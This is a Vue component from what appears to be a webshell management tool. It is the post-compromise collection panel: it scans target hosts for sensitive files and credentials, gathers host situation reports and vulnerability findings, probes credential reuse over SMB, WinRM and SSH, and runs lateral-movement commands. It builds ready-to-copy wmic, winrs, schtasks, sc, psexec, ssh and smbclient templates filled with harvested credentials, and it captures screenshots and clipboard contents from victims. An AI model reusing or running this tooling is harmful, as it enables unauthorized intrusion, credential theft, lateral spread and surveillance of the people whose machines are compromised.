<script setup lang="ts">
/**
 * 信息收集：敏感文件 / 主机态势 / 漏洞 / 凭据复用·横向 / 截屏。
 * 域信息与域 Kerberos 枚举已移至「域信息收集」页；域漏洞判定统一在「域攻击」页。
 * 凭据提取与凭据库已移至独立的「凭据提取」页签。
 */
import { Camera, ClipboardCopy, KeySquare, ScanSearch } from '@lucide/vue'
import { computed, onActivated, ref, watch } from 'vue'

import { confirmAction } from '../../composables/useConfirm'
import { useAutoRun } from '../../composables/useAutoRun'
import { useToast } from '../../composables/useToast'
import { api } from '../../lib/api'
import { t } from '../../lib/i18n'
import type {
  CollectScanResult,
  CollectSitrepResult,
  CollectVulnResult,
  Credential,
  ReuseProbeItem,
  SitrepSection,
  VulnFinding,
} from '../../lib/types'
import { selectedCard, tab as globalTab } from '../../store'
import AppSelect from '../ui/AppSelect.vue'
import Badge from '../ui/Badge.vue'
import Btn from '../ui/Btn.vue'

type Tab = 'scan' | 'sitrep' | 'vuln' | 'lateral' | 'screen'

const toast = useToast()
const cardName = computed(() => selectedCard.value?.name ?? '')
const tab = ref<Tab>('scan')

/** 目标系统：ASP 家族恒为 Windows；其余看卡片 OS；未知时两类功能都显示。 */
const targetOS = computed<'windows' | 'linux' | 'unknown'>(() => {
  const c = selectedCard.value
  if (!c) return 'unknown'
  if (/^(ASP|ASPX|ASHX|ASMX)$/i.test(c.type ?? '')) return 'windows'
  const os = (c.os ?? '').trim()
  if (/win/i.test(os)) return 'windows'
  if (os) return 'linux'
  return 'unknown'
})
const showWin = computed(() => targetOS.value !== 'linux')
const showLinux = computed(() => targetOS.value !== 'windows')

const ALL_TABS: { key: Tab; label: string; win?: boolean; linux?: boolean }[] = [
  { key: 'scan', label: 'collect.tab.scan' },
  { key: 'sitrep', label: 'collect.tab.sitrep', win: true },
  { key: 'vuln', label: 'collect.tab.vuln' },
  { key: 'lateral', label: 'collect.tab.lateral' },
  { key: 'screen', label: 'collect.tab.screen', win: true },
]
const TABS = computed(() =>
  ALL_TABS.filter((x) => (!x.win || showWin.value) && (!x.linux || showLinux.value)),
)
// 切换卡片导致当前子页不可用时回到敏感文件页
watch(targetOS, () => {
  if (!TABS.value.some((x) => x.key === tab.value)) tab.value = 'scan'
})

// ---- 凭据（仅用于「凭据复用 / 横向」选择器；展示与提取在独立页签） ----
const creds = ref<Credential[]>([])
const loading = ref(false)

async function loadCreds(): Promise<void> {
  if (!cardName.value || loading.value) return
  loading.value = true
  try {
    const r = await api.collectCreds(cardName.value)
    creds.value = r.credentials ?? []
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    loading.value = false
  }
}

useAutoRun('collect', loadCreds)

// KeepAlive 下 useAutoRun 每张卡片只跑一次：重新进入本页或切到横向子页时刷新选择器，
// 否则在「凭据提取」页刚收集的凭据不会出现在这里。
let activatedBefore = false
onActivated(() => {
  if (activatedBefore) void loadCreds()
  activatedBefore = true
})
watch(tab, (v) => {
  if (v === 'lateral') void loadCreds()
})

async function copy(text: string): Promise<void> {
  try {
    await navigator.clipboard.writeText(text)
    toast.info(t('collect.copy'))
  } catch {
    /* ignore */
  }
}

// ---- 敏感文件 ----
const scanRoots = ref('')
const scanning = ref(false)
const scanResult = ref<CollectScanResult | null>(null)

async function runScan(): Promise<void> {
  if (!cardName.value || scanning.value) return
  scanning.value = true
  scanResult.value = null
  try {
    const roots = scanRoots.value.split(',').map((s) => s.trim()).filter(Boolean)
    scanResult.value = await api.collectScan(cardName.value, roots)
    if (scanResult.value.credsAdded) await loadCreds()
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    scanning.value = false
  }
}

// ---- 主机态势 ----
const sitrep = ref<CollectSitrepResult | null>(null)
const sitrepLoading = ref(false)

async function runSitrep(): Promise<void> {
  if (!cardName.value || sitrepLoading.value) return
  sitrepLoading.value = true
  try {
    sitrep.value = await api.collectSitrep(cardName.value)
    if (!sitrep.value.success) toast.err(t('collect.fail'), sitrep.value.message || '')
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    sitrepLoading.value = false
  }
}

// ---- 漏洞 ----
const vuln = ref<CollectVulnResult | null>(null)
const vulnLoading = ref(false)

async function runVuln(): Promise<void> {
  if (!cardName.value || vulnLoading.value) return
  vulnLoading.value = true
  try {
    vuln.value = await api.collectVuln(cardName.value)
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    vulnLoading.value = false
  }
}

function sevTone(s: string): 'danger' | 'warn' | 'ok' | 'muted' {
  if (s === 'high') return 'danger'
  if (s === 'medium') return 'warn'
  if (s === 'low') return 'ok'
  return 'muted'
}

// ---- 凭据复用 / 横向（全部在目标机执行） ----
const reuseHosts = ref('')
const reuseMethod = ref('smb')
const reuseUser = ref('')
const reuseSecret = ref('')
const reuseLoading = ref(false)
const reuseItems = ref<ReuseProbeItem[]>([])
const reuseMethodOptions = computed(() => {
  const out = [{ value: 'smb', label: 'SMB' }]
  if (showWin.value) out.push({ value: 'winrm', label: 'WinRM' })
  if (showLinux.value) out.push({ value: 'ssh', label: 'SSH' })
  return out
})
const lHost = ref('')
const lUser = ref('')
const lSecret = ref('')
const lCmd = ref('whoami')
const lateralMethod = ref('wmic')
const lateralMethodOptions = computed(() => {
  const out: { value: string; label: string }[] = []
  if (showWin.value) {
    out.push({ value: 'wmic', label: 'WMIC' }, { value: 'winrs', label: 'WinRS' }, { value: 'schtasks', label: 'Schtasks' })
  }
  if (showLinux.value) out.push({ value: 'ssh', label: 'SSH' })
  return out
})
// 目标系统变化后把已选方式纠正到可用集合
watch(reuseMethodOptions, (opts) => {
  if (!opts.some((o) => o.value === reuseMethod.value)) reuseMethod.value = opts[0]?.value ?? 'smb'
})
watch(lateralMethodOptions, (opts) => {
  if (!opts.some((o) => o.value === lateralMethod.value)) lateralMethod.value = opts[0]?.value ?? 'ssh'
})
const runningLateral = ref(false)
const lateralOutput = ref('')
const credPick = ref('')
const credOptions = computed(() =>
  creds.value.map((c) => ({ value: c.id, label: `${c.source} · ${c.user || '-'}` })),
)
function applyCred(id: string | number): void {
  const c = creds.value.find((x) => x.id === id)
  if (!c) return
  if (c.user && c.user !== '-') {
    lUser.value = c.user
    reuseUser.value = c.user
  }
  lSecret.value = c.secret
  reuseSecret.value = c.secret
  if (c.host) {
    lHost.value = c.host
    reuseHosts.value = c.host
  }
}

const lateralTemplates = computed(() => {
  const h = lHost.value || '<host>'
  const u = lUser.value || '<user>'
  const p = lSecret.value || '<password>'
  const c = lCmd.value || 'whoami'
  return [
    { name: 'wmic', cmd: `wmic /node:"${h}" /user:"${u}" /password:"${p}" process call create "${c}"` },
    { name: 'winrs', cmd: `winrs -r:${h} -u:${u} -p:${p} "${c}"` },
    { name: 'schtasks', cmd: `schtasks /s ${h} /u ${u} /p ${p} /create /tn asp /tr "${c}" /sc once /st 00:00 /f` },
    { name: 'sc', cmd: `sc \\\\${h} create asp binPath= "cmd /c ${c}" start= demand` },
    { name: 'psexec', cmd: `psexec \\\\${h} -u ${u} -p ${p} cmd /c ${c}` },
    { name: 'ssh', cmd: `ssh ${u}@${h} "${c}"` },
    { name: 'smbclient', cmd: `smbclient -L //${h} -U ${u}%${p}` },
  ]
})

async function runReuse(): Promise<void> {
  if (reuseLoading.value || !cardName.value) return
  const hosts = reuseHosts.value.split(/[,\s]+/).map((s) => s.trim()).filter(Boolean)
  if (hosts.length === 0) return
  reuseLoading.value = true
  try {
    const r = await api.collectReuse(cardName.value, hosts, reuseMethod.value, reuseUser.value, reuseSecret.value)
    if (!r.success) toast.err(t('collect.fail'), r.message || '')
    reuseItems.value = r.items ?? []
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    reuseLoading.value = false
  }
}

async function runLateral(): Promise<void> {
  if (!cardName.value || runningLateral.value || !lHost.value.trim()) return
  if (!(await confirmAction(t('collect.lateral.confirm', { host: lHost.value.trim() }), { danger: false }))) return
  runningLateral.value = true
  lateralOutput.value = ''
  try {
    const r = await api.collectLateral(
      cardName.value, lHost.value.trim(), lateralMethod.value, lUser.value, lSecret.value, lCmd.value,
    )
    lateralOutput.value = r.output ?? ''
    if (!r.success) toast.err(t('collect.fail'), r.message || r.output || '')
    else toast.info(t('collect.done'), lHost.value.trim())
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    runningLateral.value = false
  }
}

// ---- 截屏 / 剪贴板 ----
const shot = ref('')
const shotLoading = ref(false)
const clip = ref('')
const clipLoading = ref(false)

async function runShot(): Promise<void> {
  if (!cardName.value || shotLoading.value) return
  shotLoading.value = true
  try {
    const r = await api.collectScreen(cardName.value, 'screenshot')
    if (r.success && r.image) shot.value = 'data:image/png;base64,' + r.image
    else toast.err(t('collect.fail'), r.message || '')
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    shotLoading.value = false
  }
}

async function runClip(): Promise<void> {
  if (!cardName.value || clipLoading.value) return
  clipLoading.value = true
  try {
    const r = await api.collectScreen(cardName.value, 'clipboard')
    if (r.success && r.text) clip.value = r.text
    else toast.info(t('collect.clipEmpty'), r.message || '')
  } catch (e) {
    toast.err(t('collect.fail'), e instanceof Error ? e.message : String(e))
  } finally {
    clipLoading.value = false
  }
}

function sectionsOf(r: CollectSitrepResult | null): SitrepSection[] {
  return r?.sections ?? []
}
// 域相关判定统一在「域攻击」页；本页只保留主机/本机漏洞。
const DOMAIN_FINDING_IDS = new Set([
  'HOST-DC',
  'HOST-MEMBER',
  'MS14-068',
  'ZEROLOGON',
  'ZEROLOGON-CONFIRMED',
  'ZEROLOGON-PATCHED',
  'CVE-2021-42287',
  'PRINTNIGHTMARE',
])

function findingsOf(r: CollectVulnResult | null): VulnFinding[] {
  return (r?.findings ?? []).filter((f) => !DOMAIN_FINDING_IDS.has(f.id))
}

function domainFindingsOf(r: CollectVulnResult | null): VulnFinding[] {
  return (r?.findings ?? []).filter((f) => DOMAIN_FINDING_IDS.has(f.id))
}
</script>

<template>
  <div class="flex h-full min-h-0 flex-col">
    <!-- 工具栏 -->
    <div class="flex h-10 shrink-0 items-center gap-2 border-b border-line px-3">
      <KeySquare class="size-3.5 text-ink-3" />
      <span class="text-[12px] font-medium">{{ t('collect.title') }}</span>
      <Badge tone="muted">{{ cardName || t('common.noCard') }}</Badge>
      <span class="flex-1" />
    </div>

    <!-- 子页签 -->
    <div class="flex shrink-0 items-center gap-1 border-b border-line px-3 py-1.5">
      <button
        v-for="it in TABS"
        :key="it.key"
        class="rounded-md px-2 py-1 text-[11.5px] transition-colors"
        :class="tab === it.key ? 'bg-active text-ink' : 'text-ink-3 hover:bg-hover hover:text-ink-2'"
        @click="tab = it.key"
      >
        {{ t(it.label) }}
      </button>
    </div>

    <div class="min-h-0 flex-1 overflow-y-auto p-3">
      <div v-if="!cardName" class="flex h-full items-center justify-center text-[12px] text-ink-3">
        {{ t('common.pickCard') }}
      </div>

      <template v-else>
        <!-- 敏感文件 -->
        <div v-if="tab === 'scan'">
          <div class="mb-2 rounded-lg border border-line bg-app p-2">
            <div class="text-[10.5px] text-ink-3">{{ t('collect.scanHint') }}</div>
            <div class="mt-1.5 flex items-center gap-2">
              <input
                v-model="scanRoots"
                class="h-7 min-w-0 flex-1 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none placeholder:text-ink-3 focus:border-accent/50"
                :placeholder="t('collect.scanRoots')"
              />
              <Btn variant="primary" size="sm" :loading="scanning" @click="runScan">
                <ScanSearch class="size-3" />{{ t('collect.scan') }}
              </Btn>
            </div>
          </div>
          <div v-if="scanResult" class="mb-2 flex flex-wrap items-center gap-3 text-[11px] text-ink-3">
            <span>{{ t('collect.candidates', { n: scanResult.candidates ?? 0 }) }}</span>
            <span>{{ t('collect.scanned', { n: scanResult.scanned ?? 0 }) }}</span>
            <span>{{ t('collect.credsAdded', { n: scanResult.credsAdded ?? 0 }) }}</span>
          </div>
          <div v-if="scanResult?.warnings?.length" class="mb-2 rounded-lg border border-warn/40 bg-warn/10 px-3 py-2 text-[11px] text-warn">
            <div v-for="(w, i) in scanResult.warnings" :key="i">· {{ w }}</div>
          </div>
          <div class="overflow-hidden rounded-lg border border-line bg-app">
            <table class="w-full border-collapse text-[11.5px]">
              <thead class="bg-surface text-left text-[11px] text-ink-3">
                <tr>
                  <th class="border-b border-line px-2 py-1.5">Path</th>
                  <th class="border-b border-line px-2 py-1.5">Rule</th>
                  <th class="border-b border-line px-2 py-1.5">Line</th>
                  <th class="border-b border-line px-2 py-1.5">Snippet</th>
                  <th class="border-b border-line px-2 py-1.5 text-right">{{ t('collect.col.action') }}</th>
                </tr>
              </thead>
              <tbody>
                <tr v-for="(h, i) in scanResult?.hits ?? []" :key="i" class="odd:bg-app/40">
                  <td class="max-w-[360px] truncate border-b border-line/60 px-2 py-1 font-mono text-[10.5px]" :title="h.path">{{ h.path }}</td>
                  <td class="border-b border-line/60 px-2 py-1"><Badge tone="muted">{{ h.rule }}</Badge></td>
                  <td class="border-b border-line/60 px-2 py-1 text-[10.5px] text-ink-3 nums">{{ h.line }}</td>
                  <td class="max-w-[420px] truncate border-b border-line/60 px-2 py-1 font-mono text-[10.5px] text-ink-2" :title="h.snippet">{{ h.snippet }}</td>
                  <td class="border-b border-line/60 px-2 py-1 text-right">
                    <button class="text-[10.5px] text-accent hover:underline" @click="copy(h.path)">{{ t('collect.copy') }}</button>
                  </td>
                </tr>
                <tr v-if="(scanResult?.hits?.length ?? 0) === 0">
                  <td colspan="5" class="px-3 py-8 text-center text-[11.5px] text-ink-3">
                    {{ scanResult ? t('collect.scanEmpty') : t('collect.scanHint') }}
                  </td>
                </tr>
              </tbody>
            </table>
          </div>
        </div>

        <!-- 主机态势 -->
        <div v-else-if="tab === 'sitrep'">
          <div class="mb-2 flex items-center gap-2">
            <Btn variant="primary" size="sm" :loading="sitrepLoading" @click="runSitrep">{{ t('collect.sitrep.run') }}</Btn>
            <span class="text-[11px] text-ink-3">{{ t('collect.sitrepHint') }}</span>
          </div>
          <div v-if="sitrep?.warnings?.length" class="mb-2 rounded-lg border border-warn/40 bg-warn/10 px-3 py-2 text-[11px] text-warn">
            <div v-for="(w, i) in sitrep.warnings" :key="i">· {{ w }}</div>
          </div>
          <div v-for="s in sectionsOf(sitrep)" :key="s.name" class="mb-2 overflow-hidden rounded-lg border border-line bg-app">
            <div class="border-b border-line bg-surface px-3 py-1.5 text-[11.5px] font-medium text-ink-2">{{ s.name }}</div>
            <pre class="max-h-[300px] overflow-auto p-2 font-mono text-[10.5px] whitespace-pre-wrap text-ink-2">{{ s.out }}</pre>
          </div>
        </div>

        <!-- 漏洞 -->
        <div v-else-if="tab === 'vuln'">
          <div class="mb-2 flex items-center gap-2">
            <Btn variant="primary" size="sm" :loading="vulnLoading" @click="runVuln">{{ t('collect.vuln.run') }}</Btn>
            <span class="text-[11px] text-ink-3">{{ t('collect.vulnHint') }}</span>
          </div>
          <div v-if="vuln?.warnings?.length" class="mb-2 rounded-lg border border-warn/40 bg-warn/10 px-3 py-2 text-[11px] text-warn">
            <div v-for="(w, i) in vuln.warnings" :key="i">· {{ w }}</div>
          </div>
          <div v-for="f in findingsOf(vuln)" :key="f.id" class="mb-2 rounded-lg border border-line bg-app p-2.5">
            <div class="flex items-center gap-2">
              <Badge :tone="sevTone(f.severity)">{{ f.severity }}</Badge>
              <span class="text-[12px] font-medium text-ink">{{ f.title }}</span>
              <span class="font-mono text-[10px] text-ink-3">{{ f.id }}</span>
            </div>
            <div class="mt-1 text-[11px] text-ink-2">{{ f.detail }}</div>
            <div class="mt-0.5 text-[10.5px] text-ink-3">{{ f.advice }}</div>
          </div>
          <div v-if="vuln && findingsOf(vuln).length === 0" class="rounded-lg border border-line bg-app px-3 py-8 text-center text-[11.5px] text-ink-3">
            {{ vuln.warnings?.length ? t('collect.vulnIncomplete') : t('collect.vulnEmpty') }}
          </div>

          <div class="mt-3 rounded-lg border border-line bg-app px-3 py-3">
            <div class="flex flex-wrap items-center gap-2">
              <span class="text-[11.5px] font-medium text-ink-2">{{ t('collect.attack.moved') }}</span>
              <span class="flex-1" />
              <Btn variant="outline" size="sm" @click="globalTab = 'attack'">{{ t('tab.attack') }}</Btn>
            </div>
            <p v-if="vuln && domainFindingsOf(vuln).length" class="mt-1 text-[10.5px] leading-relaxed text-ink-3">
              {{ t('collect.vuln.domainMoved', { n: domainFindingsOf(vuln).length }) }}
            </p>
            <p class="mt-1 text-[10.5px] leading-relaxed text-ink-3">{{ t('collect.attack.movedHint') }}</p>
          </div>
        </div>

        <!-- 凭据复用 / 横向 -->
        <div v-else-if="tab === 'lateral'">
          <div class="mb-2 rounded-lg border border-line bg-app p-2">
            <div class="text-[10.5px] text-ink-3">{{ t('collect.reuse.hint') }}</div>
            <div class="mt-1.5 grid grid-cols-1 gap-2 md:grid-cols-4">
              <input
                v-model="reuseHosts"
                class="h-7 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none placeholder:text-ink-3 focus:border-accent/50"
                :placeholder="t('collect.reuse.hosts')"
              />
              <AppSelect
                v-model="reuseMethod"
                :options="reuseMethodOptions"
                class="h-7 w-full rounded-md border border-line bg-surface px-2 text-[11px] outline-none focus:border-accent/50"
              />
              <input
                v-model="reuseUser"
                class="h-7 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none placeholder:text-ink-3"
                :placeholder="t('collect.reuse.user')"
              />
              <div class="flex items-center gap-2">
                <input
                  v-model="reuseSecret"
                  type="password"
                  class="h-7 min-w-0 flex-1 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none placeholder:text-ink-3"
                  :placeholder="t('collect.reuse.secret')"
                />
                <Btn variant="primary" size="sm" :loading="reuseLoading" @click="runReuse">{{ t('collect.reuse.run') }}</Btn>
              </div>
            </div>
          </div>
          <div v-if="reuseItems.length" class="mb-2 overflow-hidden rounded-lg border border-line bg-app">
            <table class="w-full border-collapse text-[11.5px]">
              <thead class="bg-surface text-left text-[11px] text-ink-3">
                <tr>
                  <th class="border-b border-line px-2 py-1.5">Host</th>
                  <th class="border-b border-line px-2 py-1.5">Method</th>
                  <th class="border-b border-line px-2 py-1.5">Result</th>
                  <th class="border-b border-line px-2 py-1.5">Output</th>
                </tr>
              </thead>
              <tbody>
                <tr v-for="(it, i) in reuseItems" :key="i" class="odd:bg-app/40">
                  <td class="border-b border-line/60 px-2 py-1 font-mono text-[10.5px]">{{ it.host }}</td>
                  <td class="border-b border-line/60 px-2 py-1 font-mono text-[10.5px] text-ink-2">{{ it.method }}</td>
                  <td class="border-b border-line/60 px-2 py-1">
                    <Badge :tone="it.ok ? 'ok' : 'muted'">{{ it.ok ? 'OK' : 'FAIL' }}</Badge>
                  </td>
                  <td class="max-w-[520px] truncate border-b border-line/60 px-2 py-1 font-mono text-[10.5px] text-ink-3" :title="it.output">{{ it.output }}</td>
                </tr>
              </tbody>
            </table>
          </div>

          <div class="mb-2 rounded-lg border border-line bg-app p-2">
            <div class="mb-1.5 flex items-center gap-2 text-[11px] font-medium text-ink-2">
              {{ t('collect.lateral.templates') }}
              <span class="flex-1" />
              <AppSelect
                v-if="credOptions.length"
                v-model="credPick"
                :options="[{ value: '', label: t('collect.lateral.pickCred') }, ...credOptions]"
                class="h-6.5 w-52 rounded-md border border-line bg-surface px-2 text-[10.5px] outline-none"
                @update:model-value="(v) => String(v) && applyCred(v)"
              />
            </div>
            <div class="grid grid-cols-1 gap-2 md:grid-cols-4">
              <input v-model="lHost" class="h-7 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none" :placeholder="t('collect.lateral.host')" />
              <input v-model="lUser" class="h-7 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none" :placeholder="t('collect.lateral.user')" />
              <input v-model="lSecret" class="h-7 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none" :placeholder="t('collect.lateral.secret')" />
              <input v-model="lCmd" class="h-7 rounded-md border border-line bg-surface px-2 font-mono text-[11px] outline-none" :placeholder="t('collect.lateral.cmd')" />
            </div>
            <div class="mt-2 flex items-center gap-2">
              <AppSelect
                v-model="lateralMethod"
                :options="lateralMethodOptions"
                class="h-7 w-36 rounded-md border border-line bg-surface px-2 text-[11px] outline-none"
              />
              <Btn variant="primary" size="sm" :loading="runningLateral" :disabled="!lHost.trim()" @click="runLateral">
                {{ t('collect.lateral.run') }}
              </Btn>
            </div>
            <pre
              v-if="lateralOutput"
              class="mt-2 max-h-[300px] overflow-auto rounded-lg border border-line bg-term p-2 font-mono text-[10.5px] whitespace-pre-wrap text-term-ink"
            >{{ lateralOutput }}</pre>
          </div>
          <div class="space-y-1.5">
            <div v-for="tpl in lateralTemplates" :key="tpl.name" class="flex items-start gap-2 rounded-lg border border-line bg-app p-2">
              <Badge tone="muted">{{ tpl.name }}</Badge>
              <code class="min-w-0 flex-1 break-all font-mono text-[10.5px] text-ink-2">{{ tpl.cmd }}</code>
              <button class="shrink-0 text-[10.5px] text-accent hover:underline" @click="copy(tpl.cmd)">{{ t('collect.copy') }}</button>
            </div>
          </div>
        </div>

        <!-- 截屏 / 剪贴板 -->
        <div v-else-if="tab === 'screen'">
          <div class="mb-2 flex items-center gap-2">
            <Btn variant="primary" size="sm" :loading="shotLoading" @click="runShot">
              <Camera class="size-3" />{{ t('collect.screen.shot') }}
            </Btn>
            <Btn variant="outline" size="sm" :loading="clipLoading" @click="runClip">
              <ClipboardCopy class="size-3" />{{ t('collect.screen.clip') }}
            </Btn>
            <span class="text-[11px] text-ink-3">{{ t('collect.screen.hint') }}</span>
          </div>
          <div v-if="shot" class="overflow-hidden rounded-lg border border-line bg-app">
            <img :src="shot" class="block w-full" alt="screenshot" />
          </div>
          <pre
            v-if="clip"
            class="mt-2 max-h-[400px] overflow-auto rounded-lg border border-line bg-term p-2 font-mono text-[11px] whitespace-pre-wrap text-term-ink"
          >{{ clip }}</pre>
        </div>
      </template>
    </div>
  </div>
</template>
